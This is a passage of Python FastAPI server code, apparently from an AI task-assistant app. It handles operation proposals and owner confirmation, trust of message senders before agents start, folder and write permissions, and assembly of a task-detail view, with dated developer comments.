    if kind == 'message.retriage': return retriage_message(mid)
    if kind == 'task.ask_agent': return task_reason_ask(tid, {'to': p.get('who'), 'text': p.get('text')})
    if kind == 'task.share':
        from . import concierge
        who = (concierge.person(store, str(p.get('who') or '')) or {}).get('Email')
        if not who: raise HTTPException(422, f"no address for {p.get('who') or 'nobody'} - say their email address")
        return task_email(tid, TaskEmailBody(to=who, about=str(p.get('about') or '')))
    if kind == 'report.create':
        # the same road the Reports tab takes (validate, then save_source) - never an assistant-only path (PW-194)
        from . import compose
        cfg = dict(p.get('config') or {})
        from .reports import OWNER_SAVES_CODE, code_in
        if code_in(cfg): raise RuntimeError(f'Not created: {OWNER_SAVES_CODE}')
        ok, why = compose.validate(store, cfg)
        if not ok: raise RuntimeError(why)
        title = str(cfg.get('title') or '').strip()
        if any(x.get('Channel') == 'report' and str(x.get('Address') or '').casefold() == title.casefold() for x in store.list_sources(active_only=False)):
            raise RuntimeError(f'a report named {title!r} already exists - open it under Reports')
        enabled = bool(p.get('enabled', True))
        out = save_source(SourceBody(Channel='report', Address=title, Active=enabled, ConfigJson=json.dumps(cfg)))
        return {**out, 'title': title, 'type': cfg.get('type'), 'enabled': enabled, 'link': f"#report={out['sourceId']}"}
    if kind == 'connection.create':
        # the same road the Connections tab takes; a secret never rides a proposal, and the card stays off until authorized (PW-196)
        # ...by the one rule that says what a secret's key is (build.secretish - the setup's own)
        from .build import secretish
        typ, name = str(p.get('type') or ''), str(p.get('name') or '')
        cfg = {k: v for k, v in (p.get('config') or {}).items() if not secretish(k)}
        body = (ConnectorBody(ConnectorId=tid, ConfigJson=json.dumps(cfg) if cfg else None, Scope=p.get('scope') or None) if tid
                else ConnectorBody(Type=typ, Name=name, ConfigJson=json.dumps(cfg) if cfg else None, Scope=p.get('scope') or None, Active=False))
        out = save_connector(body)
        c = store.get_connector(out['connectorId'], with_secret=True) or {}
        state = ('authorization pending' if not c.get('Secret') else 'connected' if c.get('LastSyncAt') and not c.get('LastError')
                 else 'validation failed' if c.get('LastError') else 'saved, not yet verified')
        return {'connectorId': out['connectorId'], 'type': c.get('Type') or typ, 'name': c.get('Name') or name, 'state': state,
                'active': bool(c.get('Active')), 'link': f"#connector={out['connectorId']}"}
    if kind == 'pipe.clear':
        from . import concierge
        # a SELECTOR names the set - the model's, checked by select_items - and nothing else clears: a word list matching the
        # owner's sentence used to sweep whatever it hit (2026-10-08: "all these should not exist as hard coded rules")
        # ...or `keys`: scope table, the batch that was on the table when it was asked
        if not p.get('select') and not p.get('keys'): raise HTTPException(422, 'name the set to clear (select) - nothing was cleared')
        return concierge.clear_selected(store, p.get('select') or {}, ACTOR, keys=p.get('keys'))
    if kind in ('pipe.defer', 'pipe.close'):
        from . import concierge
        if not p.get('select'): raise HTTPException(422, 'name the set (select) - nothing was changed')
        try: return (concierge.defer_selected(store, p['select'], p.get('until'), ACTOR) if kind == 'pipe.defer'
                     else concierge.close_selected(store, p['select'], ACTOR))
        except ValueError as e: raise HTTPException(422, str(e))
    if kind in ('pipe.remove', 'pipe.block', 'pipe.mine'):
        # the phone's yes to rows the model chose (bulk.py): checked again against the rail as it is now, each by its own button's road
        from . import bulk, concierge
        if not p.get('select'): raise HTTPException(422, 'name the rows (select) - nothing was changed')
        verb = bulk.VERBS[kind]
        rows = [i for i in concierge.select_items(store, p['select']) if not bulk.refusal(i, verb)]
        out = bulk.act(store, verb, rows, ACTOR, str(p.get('learn')).strip().lower() in ('true', '1', 'yes'))
        return {'done': len(out['done']), 'stuck': len(out['stuck']), 'rules': out['rules'], 'links': [bulk.link(i) for i in out['done']], 'verb': verb}
    if kind == 'agents.stop':
        # the phone's yes to the agents the model named (bulk.stop): only those still running now, each by its page's Stop and save
        from . import bulk
        every, asked = set(bulk.running(store)), bulk.tids(p.get('refs'))
        out = bulk.stop(store, [t for t in asked if t in every], ACTOR)
        return {**out, 'idle': [t for t in asked if t not in every]}
    # ...and the page-only buttons, on a phone's yes (concierge._paged): the page's own handlers
    if kind == 'rule.change':
        if p.get('how') != 'remove': raise HTTPException(422, 'a rule is edited on its page')
        return delete_policy(int(op['target']))
    if kind == 'deleted.restore': return deleted_restore(int(op['target']))
    if kind in ('hub.comment', 'hub.vote'):
        from . import handbook as hub
        _require_hub_enabled()
        lid = int(op['target'])
        if not store.lore_get(lid): raise HTTPException(404, 'no such entry')
        if kind == 'hub.vote': return hub.vote(store, lid, 1 if p.get('up', True) else -1, ACTOR)
        text = ' '.join(str(p.get('text') or '').split())[:4000]
        if not text: raise HTTPException(422, 'say something')
        return {'commentId': store.lore_comment(lid, text, ACTOR)}
    raise HTTPException(501, f'{kind} has no shared handler yet')

@app.post('/api/operations/{oid}/preview')
def preview_operation(oid: str):
    """A dry run of a proposed report (PW-195): read-only, files nothing, sends nothing, activates nothing, starts nothing."""
    from . import scopes
    op = operations.get(store, oid)
    if not op or op['kind'] != 'report.create': raise HTTPException(404, 'nothing to preview')
    cfg = dict((op['params'] or {}).get('config') or {})
    if scopes.kind_of(cfg.get('type'), cfg, None, store) != 'read':
        raise HTTPException(422, f"{cfg.get('type')} writes to a system, or runs what you have not run before - a dry run would too; run it from Reports once created")
    for k in ('deliver', 'alert', 'triage', 'on_startup', 'cron', 'every_minutes', 'daily_at'): cfg.pop(k, None)
    return report_preview(cfg)

@app.post('/api/operations')
def propose_operation(body: OperationBody):
    try: return operations.propose(store, body.kind, body.target, body.params, ACTOR)
    except ValueError as e: raise HTTPException(422, str(e))

@app.get('/api/operations/{oid}')
def get_operation(oid: str):
    op = operations.get(store, oid)
    if not op: raise HTTPException(404, 'no such proposal')
    return op

@app.patch('/api/operations/{oid}')
def edit_operation(oid: str, body: OperationEdit):
    try: return operations.revise(store, oid, body.params, ACTOR)
    except ValueError as e: raise HTTPException(404 if 'no such' in str(e) else 422, str(e))

@app.delete('/api/operations/{oid}')
def cancel_operation(oid: str):
    try: return operations.cancel(store, oid, ACTOR)
    except ValueError as e: raise HTTPException(404, str(e))

@app.post('/api/operations/{oid}/execute')
def execute_operation(oid: str, body: OperationConfirm, background: BackgroundTasks):
    """The confirmation button: the structured proposal, by id and version - never a phrase sent back
    through an interpreter. Stale or cancelled is 409 with the reason; a failed handler is reported as
    such; a repeated click is the first receipt again (PW-124, PW-125)."""
    op = operations.get(store, oid)
    if not op: raise HTTPException(404, 'no such proposal')
    from . import concierge
    try: table = concierge.on_table(store, op)            # read before it runs: a close takes the item off the table
    except Exception as e:
        logger.debug(f'on_table failed for {oid}: {e}'); table = False
    out = operations.execute(store, oid, body.version, lambda: _run_operation(op, background), ACTOR)
    # the receipt is the fact of what happened, in the chat, after it happened (PW-125)
    # ...and the page shows THAT line, not a shorter one of its own beside it (two "Done"s per click)
    # ...and when it did not happen, its way on (concierge.recover): the choices ride under that line
    try:
        turn = concierge.receipt_turn(store, out, ACTOR, table=table, press=True)
        out = {**out, 'receipt': turn['say'], 'chips': turn['chips']}
        # ...and a press on the table's task view lands in the chat now, not on its next 30-second read (Stream B, 2026-10-18)
        if table: live_bus.emit(live_bus.CHAT)
    except Exception as e: logger.debug(f'no receipt recorded for {oid}: {e}')
    # ...and a press on a proposal that moved or was cancelled answers with that line and its buttons, so the page shows the one
    # recorded receipt with its way on - the bare 409 had the page write a second line of its own, "Say it again", and only Next
    # ...AND A START ANSWERS WITH ITS CHAT AS IT NOW STANDS (a walk, 2026-12-05: his Send to agent drew its working dots, then the lines the start
    # wrote - his ask, "You stopped watching it" - landed above them and pushed them down): the page opens the chat on this one read, every
    # line in its place with the turn at work under it (task_open), and nothing it draws after moves
    if out['status'] == 'done' and isinstance(o := out.get('outcome'), dict) and o.get('started'):
        try: out = {**out, 'open': task_open(int(o.get('taskId') or op['TargetId']))}
        except Exception as e: logger.debug(f'no chat read with the start of {oid}: {e}')
    if out['status'] in ('stale', 'cancelled'):
        return JSONResponse({'detail': out.get('error') or out['status'], 'status': out['status'], 'receipt': out.get('receipt'),
                             'chips': out.get('chips') or [], 'op': operations.get(store, oid)}, status_code=409)
    return out

@app.get('/api/tasks/{task_id}/history')
def task_history(task_id: int):
    if not store.get_task(task_id): raise HTTPException(404, 'task not found')
    return {'data': operations.history(store, task_id=task_id)}

@app.get('/api/messages/{mid}/history')
def message_history(mid: int):
    if not store.get_message(mid): raise HTTPException(404, 'message not found')
    return {'data': operations.history(store, message_id=mid)}

@app.post('/api/tasks/{task_id}/discussion')
def task_discuss(task_id: int, body: DiscussBody):
    if not store.get_task(task_id): raise HTTPException(404, 'task not found')
    try: return {'id': operations.discuss(store, body.actor, body.body, task_id=task_id)}
    except ValueError as e: raise HTTPException(422, str(e))

@app.post('/api/messages/{mid}/discussion')
def message_discuss(mid: int, body: DiscussBody):
    if not store.get_message(mid): raise HTTPException(404, 'message not found')
    try: return {'id': operations.discuss(store, body.actor, body.body, message_id=mid)}
    except ValueError as e: raise HTTPException(422, str(e))


# ── the worker's own word on its state (workerstate.py) ────────────────────────────────────────
@app.get('/api/tasks/{task_id}/worker')
def worker_status(task_id: int):
    """Working, input needed (the question), approval needed (the action), finished (the result), failed,
    disconnected, stopped - or unknown; derived from explicit events, never from the screen (PW-222/226)."""
    if not store.get_task(task_id): raise HTTPException(404, 'task not found')
    from . import workerstate as ws
    return ws.status(store, task_id)

# WHAT HIS PRESS KEPT RUNNING (serve.py: a server a held command started) - its card reads it here: running, its link, its output's tail; Stop
@app.get('/api/tasks/{task_id}/runs/{run}')
def task_run(task_id: int, run: str):
    from . import serve
    st = serve.state(run)
    if not st.get('gone') and str(st.get('tid')) != str(task_id): raise HTTPException(404, 'not a run of this task')
    return st

@app.post('/api/tasks/{task_id}/runs/{run}/stop')
def task_run_stop(task_id: int, run: str, request: Request):
    from . import serve
    _owner_only(request, "stopping what runs is the owner's")
    st = serve.state(run)
    if not st.get('gone') and str(st.get('tid')) != str(task_id): raise HTTPException(404, 'not a run of this task')
    requested = serve.stop(run)
    current = serve.state(run)
    stopped = requested and current['phase'] == 'stopped'
    if stopped: store.audit('task', task_id, 'run_stopped', ACTOR, 'human', {'run': run})
    return {**current, 'stopped_now': stopped}

@app.post('/api/tasks/{task_id}/trust')
def task_trust(task_id: int, scope: str = '', seen: str = '', also: str = None):
    """The owner vouches for everything on this task so far (origin.raise_to). Not on guard.AGENT_WRITES, so a session
    cannot vouch for itself; a stranger who writes afterwards lowers it again. `scope` 'org': for the sender's whole organisation
    (senders.trust_org) - everyone at that domain, by mail or Teams, from now on. `seen`: the messages the Trust he pressed was drawn for
    (senders.unvouched) - others on the task by now, and nobody is trusted: he reads the new state first.
    `also`: the other tasks the card said this press starts, where it said so (origin.starts_too) - others by now, and nothing starts either."""
    from . import origin, senders, ingest as _ing
    if not store.get_task(task_id): raise HTTPException(404, 'task not found')
    # ...a press that lifts nothing starts nothing new (pressed twice, or on the phone and the desk) - it hands only what was never given (_trusted_starts)
    lifts = store.task_has_tag(task_id, _ing.HOLD_TAG) or origin.of_task(store, task_id)[0] == 'stranger'
    h = origin.hold(store, task_id) or {}
    try: org, others = _vouch(task_id, scope, seen, None if also is None else {int(x) for x in also.split(',') if x.strip().isdigit()})
    except senders.Moved as e: raise HTTPException(409, str(e))
    except ValueError as e: raise HTTPException(422, str(e))
    o, why = origin.of_task(store, task_id)
    started, said = _trust_start(task_id, lifts, org or h.get("who"))
    if said:
        from . import general, sessionrecord
        store.add_comment(task_id, sessionrecord.NOTE_ACTOR, general.ASSISTANT_TYPE, said)      # ...Taskuary's note in the chat, never the agent's turn
    return {'origin': o, 'why': why, 'started': started or '', **({'said': said} if said else {}), **({'org': org} if org else {}),
            **({'released': others} if others else {})}


def _vouch(task_id: int, scope: str = '', seen: str = '', also=None) -> tuple:
    """THE ONE TRUST PRESS (the task page, the phone, Trust and start): the sender its press names is trusted (origin.raise_to ->
    senders.vouch), or with scope 'org' their organisation (senders.trust_org) - and since a trust is a person's, not a task's, every
    other task their words held starts at once, as this one does (the owner, 2026-11-11). -> (org or None, [the other tasks it started]).
    Raises ValueError where there is no organisation to name."""
    from . import origin, senders
    was = origin.held_tasks(store, but=task_id, whole=scope == 'org')
    org = senders.trust_org(store, task_id, ACTOR, seen) if scope == 'org' else origin.raise_to(store, task_id, 'trusted', ACTOR, seen, also)
    if also is not None: was &= also          # ...one that came in since is not started by a press that never named it
    # ...each start that breaks is kept on its own task (_trust_start), never in the way of the one he pressed
    return org, [t for t in origin.released(store, was) if _trust_start(t)[0] is not None]


@app.get('/api/rulebook')
def rulebook_rows():
    "What waits for his press and what never runs, as the one rulebook says it (presspolicy.rows) - This computer's table."
    from . import presspolicy
    return {'data': presspolicy.rows()}


@app.get('/api/trusted')
def trusted_list():
    "Every sender and organisation the owner trusted (senders.trusted) - Settings -> Agent permissions, with Remove."
    from . import flow, senders
    # ...and every routine step he always approved (flow.grant)
    from . import presspolicy, sandboxsetup
    # ...and every folder he let agents into for good (sandboxsetup.let_in)
    from . import permissions
    return {'data': permissions.listing(store) + senders.trusted(store) + flow.standing_list(store) + presspolicy.pressed_list(store) + sandboxsetup.folder_list(store)}

class FolderPermission(BaseModel):
    folder: str
    access: str


@app.post('/api/trusted/folder')
def allow_folder(body: FolderPermission, request: Request):
    from . import sandboxsetup
    _owner_only(request, 'Only the owner can grant folder access')
    try: sandboxsetup.allow_folder(store, body.folder, body.access, ACTOR)
    except (OSError, ValueError) as e: raise HTTPException(422, str(e))
    return {'ok': True}


class UntrustBody(BaseModel):
    kind: str
    key: dict

@app.post('/api/trusted/remove')
def trusted_remove(body: UntrustBody, request: Request):
    from . import senders
    _owner_only(request, "taking back a trust is the owner's")
    from . import flow
    from . import presspolicy, sandboxsetup
    if body.kind == 'agent_permission':
        from . import permissions
        done = permissions.revoke(store, body.key, ACTOR)
    elif body.kind == 'wall_folder':
        try: done = sandboxsetup.take_back(store, body.key, ACTOR)
        except OSError as e: raise HTTPException(409, f"the wall could not be closed on that folder again - {e}")
    else: done = (flow.revoke(store, body.key, ACTOR) if body.kind == 'routine_write' else presspolicy.unpress(store, body.key, ACTOR)
                  if body.kind == 'pressed_once' else senders.untrust(store, body.kind, body.key, ACTOR))
    if not done:
        raise HTTPException(404, 'that trust is not on file - it was taken back already')
    return {'ok': True}


# APPROVE THIS WRITE ON SETUP (the owner, 2026-11-25): a routine's or report's write step, approved where it is set up - the one grant the run
# card's "Always approve this step" makes (verdicts.decide), so its scheduled runs write without a card. Taken back with /api/trusted/remove
@app.get('/api/sources/{sid}/writes')
def source_writes(sid: int):
    from . import flow, workflows
    if not (src := store.get_source(sid)): raise HTTPException(404, 'that routine or report is not on file')
    return {'data': flow.write_steps(store, sid, workflows.cfg_of(src))}

class AlwaysBody(BaseModel):
    step: str
    key: str

@app.post('/api/sources/{sid}/always')
def source_always(sid: int, body: AlwaysBody, request: Request):
    from . import flow
    _owner_only(request, "approving a write is the owner's")
    if not flow.grant(store, {'source_id': sid, 'step': body.step, 'key': body.key}, ACTOR):
        raise HTTPException(409, 'that step changed since this page read it - save it, then approve it')
    return {'ok': True}


def _trust_start(task_id: int, lifted: bool = True, who=None) -> tuple:
    """TRUST STARTS THE AGENT OR SAYS WHY (the owner, 2026-11-11; locked rule 13: "A press never leaves nothing happening") - THE ONE ROAD of
    every Trust press, for the task pressed and each other task the same trust released. -> (how, said): how = 'handed' / 'started' /
    'already', and `said` is '' - or how = '' with `said` the one line of what the press changed and why no agent runs (someone on it is
    still untrusted; it is only watched; nothing on it waited), written under his press by the route. A closed task says nothing. A start
    that breaks is kept on the task with its retry (blackboard.record_failure), never a bare 500 with nobody at work: (None, '').
    `lifted`: the press lifted a hold - one that lifted nothing and finds nothing unheard starts nothing. `who`: whom the press trusted."""
    from . import origin, watch
    try: how = _trusted_starts(task_id, lifted)
    except Exception as e:
        from . import blackboard as bb
        logger.warning(f'task {task_id}: the start Trust makes failed - {e}'); bb.record_failure(store, task_id, e, 'assistant'); return None, ''
    t = store.get_task(task_id) or {}
    if how or not lifted or t.get('Status') in watch.CLOSED: return how, ''
    now = f"{who}'s mail now reaches agents." if who else 'Their mail now reaches agents.'
    if (o := origin.of_task(store, task_id))[0] == 'stranger':        # ...the press trusted one sender, and another's words still stand on it
        return '', f"{now} No agent was started: {(origin.hold(store, task_id) or {}).get('line') or o[1]}"
    if watch.watching(t): return '', f"{now} This task is watched, so no agent works it - Send to agent, or your words in its box, make it yours and start one."
    return '', f"{now} Nothing on this task was waiting for one - type in its box to have its agent work it."


def _trusted_starts(task_id: int, lifted: bool = True) -> str:
    """What waited behind the hold is worked as on any task. The one question is what its agent was never given (conversation.not_given): that
    goes to it as a line that joined the thread does (ingest.thread_moved: one turn for all of it - a live session's next, an idle one woken, a
    worked conversation carried on); a task no agent worked yet starts its own. Whether a session exists answers nothing (the owner's live app,
    2026-11-23: a reopened task's press opened its old conversation without a turn). -> 'handed' / 'started' / 'already' / ''."""
    from . import general, ingest as _ing, origin, watch
    if origin.of_task(store, task_id)[0] == 'stranger': return ''       # ...still held: nothing of it reaches an agent (origin.hold)
    t = store.get_task(task_id) or {}
    if store.task_has_tag(task_id, _ing.HOLD_TAG): store.tag_task(task_id, _ing.HOLD_TAG, on=False, actor=ACTOR)
    if t.get('Status') in ('done', 'dropped'): return ''
    # ...AND HIS TRUST ON A WATCHED TASK IS HIS ASK TO WORK IT (the owner, 2026-11-30: "yes trust should start the agent"): out of Watching, made
    # a task its general agent works - as his words there make it (general.take_line) - and started below on what was held
    if lifted and watch.watching(t):
        watch.stop(store, task_id, 'owner')
        if not general.handles(t) and str(t.get('Kind') or '') != 'coding':
            store.update_task(task_id, {'Kind': 'general'}, 'owner'); store.audit('task', task_id, 'kind_by_trust', 'owner', detail={'from': t.get('Kind')})
        t = store.get_task(task_id) or t
    # ...AND A REPLY OWED IS ITS AGENT'S TO WRITE, AS AT ARRIVAL (ingest.reply_to_agent - the one hand-over; recorded on the real CLI,
    # 2026-11-13: a chat question from a sender not yet vouched for made a reply task, his Trust lifted the hold and started nobody -
    # the reply stood owed in an empty box with nothing at work): the start the hold refused is the one Trust makes
    if t.get('Kind') not in _ing.task_kinds.AGENT:
        return 'started' if lifted and store.task_has_tag(task_id, _ing.REPLY_TAG) and _ing.reply_to_agent(store, task_id) else ''
    # ...a hand-over already on its way (a second press, the phone and the desk) is that press's: the same mail is not handed twice
    if general.starting(store, task_id): return 'already'
    # Taskuary hands it on - his press is its own one line, and its pass: the one road every start of a worked agent takes (ingest.hand_unheard).
    # Its turn stands starting from the hand-over's own start (turnend.start), and only that: a row put up here after it, for a turn that had
    # already answered, stood "starting" with nothing behind it - the chat read working for good (CI, 2026-12-09: 1 run in 3)
    if _ing.hand_unheard(store, task_id): return 'handed'
    # ...AT WORK, never only there (the owner's live app, 2026-12-26: its session open and at rest, the press answered "already", and "Preparing a
    # reply" stood over a turn nobody began): one at rest is handed the items still to review, else the press says nothing waited
    from . import batch, taskstate
    live = _ing.live_agent(store, task_id)
    if live == 'run' or live and taskstate.at_work(store, task_id): return 'already'
    if lifted and batch.hand_waiting(store, task_id): return 'handed'
    if live or not lifted or general.history(store, task_id) or store.last_transcript(task_id): return ''
    # ...AND A TASK NO AGENT WORKED STARTS AS AN ARRIVAL'S DOES (ingest.start_lifted: _auto_general / _auto_code), a start that cannot run said on
    # the task with its retry (blackboard.record_failure) - a coding start of its own here broke in a bare thread, and nothing said so
    _ing._spawn(_ing._auto_general if general.handles(t) else _ing._auto_code, store, task_id)
    return 'started'

def _calendar_of(task_id: int, msgs=None):
    from . import calwrite
    try: return calwrite.of_task(store, task_id, msgs)
    except Exception as e:
        logger.debug(f'task {task_id}: the calendar ask was not read - {e}'); return None

def _owed(d: dict):
    """The promise's own message when nobody on the task's rows is waiting (wrapup.reply_target's fallback), with `OwedTo`."""
    from .wrapup import reply_target
    m = store.promised_in(d.get('task'))
    if not m or reply_target(store, d['task']['TaskId']) != m['MessageId']: return None
    return _readable(m) | {'OwedTo': store.promisee(m)}

def _earlier(d: dict) -> list:
    """The messages a triage verdict on this task named as what its ask rests on, not already the task's own."""
    own, out = {m['MessageId'] for m in d.get('messages') or []}, []
    for r in d.get('routes') or []:
        try: ids = (json.loads(r.get('VerdictJson') or '{}') or {}).get('rests_on') or []
        except (ValueError, TypeError, AttributeError): continue
        for mid in ids:
            if mid in own or any(m['MessageId'] == mid for m in out): continue
            if (m := store.get_message(mid)): out.append(_readable(m))
    # ...and the message a task was MADE FROM without being moved onto it - the owner's own promise, an Advisor idea on a closed
    # task's mail (store.made_from). Came from showed only "from email · made 3d ago" (the owner, 2026-10-26: "need more info
    # where this came from? what sent email/message/chat etc")
    for m in store.made_from(d.get('task') or {}):
        if m['MessageId'] not in own and not any(x['MessageId'] == m['MessageId'] for x in out): out.append(_readable(m))
    return out


@app.get('/api/tasks/{task_id}')
def task_detail(task_id: int, rev: str = '', whole: bool = False):
    """ONE TASK AS ITS PAGE DRAWS IT, read every 3 s while an agent works. Each setting and document its many readers ask (the owner's addresses,
    the AI pick, trusted organisations, SOUL.md for the owner's name) is read once for the whole read (store.held_settings). `whole`: every
    message in full (Came from's Show all) - else a long task's older ones ride as who, where and when (_cut_messages). The connections, the
    mailboxes and the accounts' profiles are read once for it too (readonce)."""
    from .readonce import once
    with store.held_settings(), once(): return _task_detail(task_id, rev, whole)

# A LONG TASK'S READ CARRIES ITS NEWEST MESSAGES WHOLE (the load run, 2026-11-24: a 2,000-line chat's task read was 2 MB and 6-16 s, polled every
# 3 s beside its conversation, which is where its chat is drawn from): the rest ride as who, where and when - Came from counts and names them
# and opens each conversation's first one - and in full on `whole`. The facts read off the messages (origin, repeats, the row's move) read all.
KEEP_MESSAGES = 40
_STUB = ('MessageId', 'TaskId', 'ConversationId', 'Channel', 'SourceName', 'Subject', 'SentAt', 'CreatedAt', 'FromName', 'FromEmail', 'Status', 'Direction', 'ExternalId')

def _cut_messages(d: dict, keep: set) -> None:
    """The task read `d` with only the newest KEEP_MESSAGES, each conversation's first and those in `keep` (a card's, a danger) whole; the rest
    stubs. One of the owner's own keeps its words: the page tells what he sent outside Taskuary from a reply it sent by them
    (taskLifecycle.sentElsewhere). And the routes of the whole ones, the first that made the task and the newest: what triage said (TaskPage)."""
    msgs = d.get('messages') or []
    if len(msgs) <= KEEP_MESSAGES: return
    when = lambda m: (str(m.get('SentAt') or m.get('CreatedAt') or ''), m.get('MessageId') or 0)
    whole, firsts = {m['MessageId'] for m in sorted(msgs, key=when)[-KEEP_MESSAGES:]} | set(keep), {}
    for m in sorted(msgs, key=when): firsts.setdefault(m.get('ConversationId') or m.get('SourceName') or m.get('Subject') or m['MessageId'], m['MessageId'])
    whole |= set(firsts.values())
    mine = lambda m: m.get('Status') == 'context' or m.get('Direction') == 'out'
    d['messages'] = [m if m['MessageId'] in whole else {**{k: m.get(k) for k in _STUB}, **({'BodyText': m.get('BodyText')} if mine(m) else {}), 'stub': True}
                     for m in msgs]
    rs = d.get('routes') or []
    made = next((r for r in rs if r.get('VerdictJson') or r.get('Decision') == 'create'), None)
    d['routes'] = [r for i, r in enumerate(rs) if r.get('MessageId') in whole or r is made or i >= len(rs) - KEEP_MESSAGES]
    d['messagesCut'] = sum(1 for m in d['messages'] if m.get('stub'))

def _task_detail(task_id: int, rev: str = '', whole: bool = False):
    "The task's read (_task_read), kept by what it stands on (_stood): a step its agent streams reads none of it again."
    return _revisioned(_task_read(task_id, True) if whole else _stood('task', task_id, lambda: _task_read(task_id)), rev)

# WHAT A TASK'S CHAT STANDS ON BESIDE ITS ROWS IS READ ONCE A NAME (_open_name, not `steps`): the task's read and its agent's state were made
# again at every step an agent streamed - on a 1,300-row task, 2-3 s a read while it worked (his live app, 2026-12-15). What no table holds (a
# file on disk, a setting, a session's screen) is read again after CHAT_KEPT s.
_STOOD_LOCK = threading.Lock()
def _stood(what: str, task_id: int, make):
    kept = store.__dict__.setdefault('_stood', collections.OrderedDict())
    # ...named and read apart from what this answer has read so far (store.request_reads), as _open_kept is: never a read from before a
    # write kept under a name from after it
    with _read_afresh():
        name = _open_name(task_id, steps=False)
        if name and (k := kept.get((what, task_id))) and k[0] == name and time.monotonic() - k[1] < CHAT_KEPT:
            slowwhere.note(what, 'kept'); return k[2]
        slowwhere.note(what, 'fresh' if name else 'live')
        with slowwhere.part(f'{what} read'): got = make()
    # ...kept only where the name stood through the whole read (_open_kept's rule): a start or a write that began under it is read again
    with _read_afresh(): stood = bool(name) and name == _open_name(task_id, steps=False)
    with _STOOD_LOCK:
        kept.pop((what, task_id), None)
        if stood: kept[(what, task_id)] = (name, time.monotonic(), got)
        while len(kept) > 64: kept.popitem(last=False)
    return got

def _task_read(task_id: int, whole: bool = False):
    # ...A CARD THAT IS OVER IS SENT AS ITS CHAT KEEPS IT (card.kept_rows: the owner, 2026-12-02, "the chat is a straight transcript; past cards
    # mean nothing"): its review as it settled, with its view - never read again. Only the reviews of cards still open are read (`live`)
    d = store.task_detail(task_id, live=True)
    if not d: raise HTTPException(404, 'task not found')
    from . import card, cardqueue, conversation
    q = cardqueue.state(store, task_id)
    settled = card.kept_rows(store, task_id)
    # ...ONE ROW A REVIEW, the settled one where a card settled between the two reads (walk 8, 2026-12-03: a set's tabs sent live and settled in
    # one answer - the page drew each tab twice, and kept them until it was read again)
    over = {r['ReviewId'] for r in settled}
    d['reviews'] = [r for r in d['reviews'] if r['ReviewId'] not in over and not cardqueue.obsolete_read(store, task_id, r)]
    # ...and each row of a card that is a set under tabs carries its tab's name (cardqueue.sets: the one answer to "tabs or a list")
    tabs = {t['rid']: t['name'] for ts in cardqueue.sets(store, task_id).values() for t in ts}
    d['reviews'] = [{**r, 'Tab': tabs[r['ReviewId']]} if r['ReviewId'] in tabs else r for r in d['reviews']]
    from . import batch as _batch
    if said := _batch.about(store, task_id, d['reviews']):
        d['reviews'] = [{**r, 'About': said[r['ReviewId']]} if r['ReviewId'] in said else r for r in d['reviews']]
    # ...and on a task a stranger's words hold, no card waits for a press until he trusts them: the hold and its Trust are the one move
    # (the judge's browser round, 2026-11-19: the reply drafted on a stranger's mail stood as the email card where the hold belonged)
    from . import origin as _origin
    # ...only where a stranger STARTED the task (origin.keeps_him): one who joined a task he or a known person started holds back their own
    # words, never Send on the reply to the known person (the ruling, 2026-11-19)
    if _origin.keeps_him(store, task_id):
        past_ = set(q['past'])
        d['reviews'] = [r for r in d['reviews'] if r.get('Status') != 'pending' or r['ReviewId'] in past_]
    # ...and each card as it IS (card.views: the one view every surface draws) - what the chat moved past greyed in place from this read on,
    # as it will read once its agent hears that (proposals.written_past)
    card.views(store, d['reviews'], past=q['past'], q=q)
    # ...and WHAT WAITS ON HIM, card by card, in the order the page brings them (card.waiting - the one answer to "a card waits")
    d['waits'] = [{k: c.get(k) for k in ('id', 'kind', 'sort', 'state', 'rids', 'front', 'what')} for c in card.waiting(store, task_id)]
    # a session that has ended still leaves work to close out, so the page has to know one
    # happened - the Done and Pause buttons used to vanish with the pty
    tr = store.last_transcript(task_id)
    rs = _resumable(task_id)[0]
    from . import assistant, concierge, general, origin, senders, workflows
    # ...and whether its channel can carry a reply, as /api/reviews says: without it a Teams draft offered Send, and
    # the press came back "not sent" instead of the card offering Copy & close from the start
    full = d.get('messages') or []
    routes = d.get('routes') or []
    if not whole: _cut_messages(d, {r.get('MessageId') for r in d['reviews'] + settled} | {m['MessageId'] for m in full if m.get('Danger')})
    memo = {}
    many = len(outbound.mailboxes(store)) > 1
    for r in d.get('reviews') or []:
        r['CanSend'], r['SendBlock'] = _review_send_state(memo, r)
        r['Connect'] = _review_connect(memo, r)
        r['From'], r['Moves'] = outbound.shown_from(store, r, many), hub_ws.press_moves(store, r)      # ...and where his press moves its task
    # ...and a settled one is not sent here at all: it rides on its own card in the task's chat (chatlog._serve: `row`), which the page reads it
    # from (chatRows.js) - one road, never a second copy of the same row (one transcript, pass 1)
    # the owner's own mail has nobody behind it to answer (wrapup.from_owner): the page's Reply doors read this, never a guess
    from .ingest import own_addresses, row_recipients
    from .wrapup import from_owner, reads_reply_row
    me, memo = own_addresses(store), {}
    for m in d.get('messages') or []:
        if m.get('stub'): continue
        m['FromOwner'] = from_owner(store, m, me)
        # ...and whether ANYBODY reads a reply to it - a person, not the owner nor a machine (wrapup.reads_reply_row): the page's Reply doors read it
        m['ReadsReply'] = reads_reply_row(store, m, me)
        # ...and whom it went to, by name - Came from showed only the sender (the owner, 2026-11-03: "we should be able to see who else was on email")
        if (rc := row_recipients(store, m, me, memo)): m['Recipients'] = rc
    from . import batch as _batch
    batch_rows = store.batch_items(task_id)
    batch_outside = bool(batch_rows) and _batch.outside(store, task_id)
    from . import landing as _land
    session = hub_term.for_task(task_id, tail=3, details=False)
    judged, ran, story = _brainroute().judged(store, task_id), _workerstate().ended(store, task_id), _agent_story(task_id)
    left = _workerstate().left_asking(store, task_id) if ran else []         # what a run that is over was still asking the owner
    # ...each reader handed the messages already read, and every verdict in one read: on a 1,500-line chat each asked again, line by
    # line, and the page drew a spinner over an empty frame while it did (the owner, 2026-11-01: "this still happens")
    msgs, verdicts = full, store.task_verdicts(task_id)
    o = dict(zip(('origin', 'why'), origin.of_task(store, task_id, msgs)))
    held = o['origin'] == 'stranger' and origin.hold(store, task_id)
    dm = next((m for m in msgs if m.get('Danger')), {})
    # THE ONE MOVE ITS ROW FILLS (rulebook.recommended: its agent's own turn and the task's facts) - the same field the rail's item on the
    # table carries (_pile_payload), so the task page and the canvas light one button and neither asks the Advisor
    from . import rulebook, watch
    known = {'task': d['task'], 'story': story, 'judged': judged, 'ended': ran, 'messages': msgs}       # ...and asks nothing this read knows
    from .checkback import held as check_held
    return _revisioned({**d,'task': {**d['task'], 'Skill': _skill_brief(d['task']), 'CheckBackHeld': check_held(store, d['task'])}, 'recommended': rulebook.recommended_task(store, task_id, known),
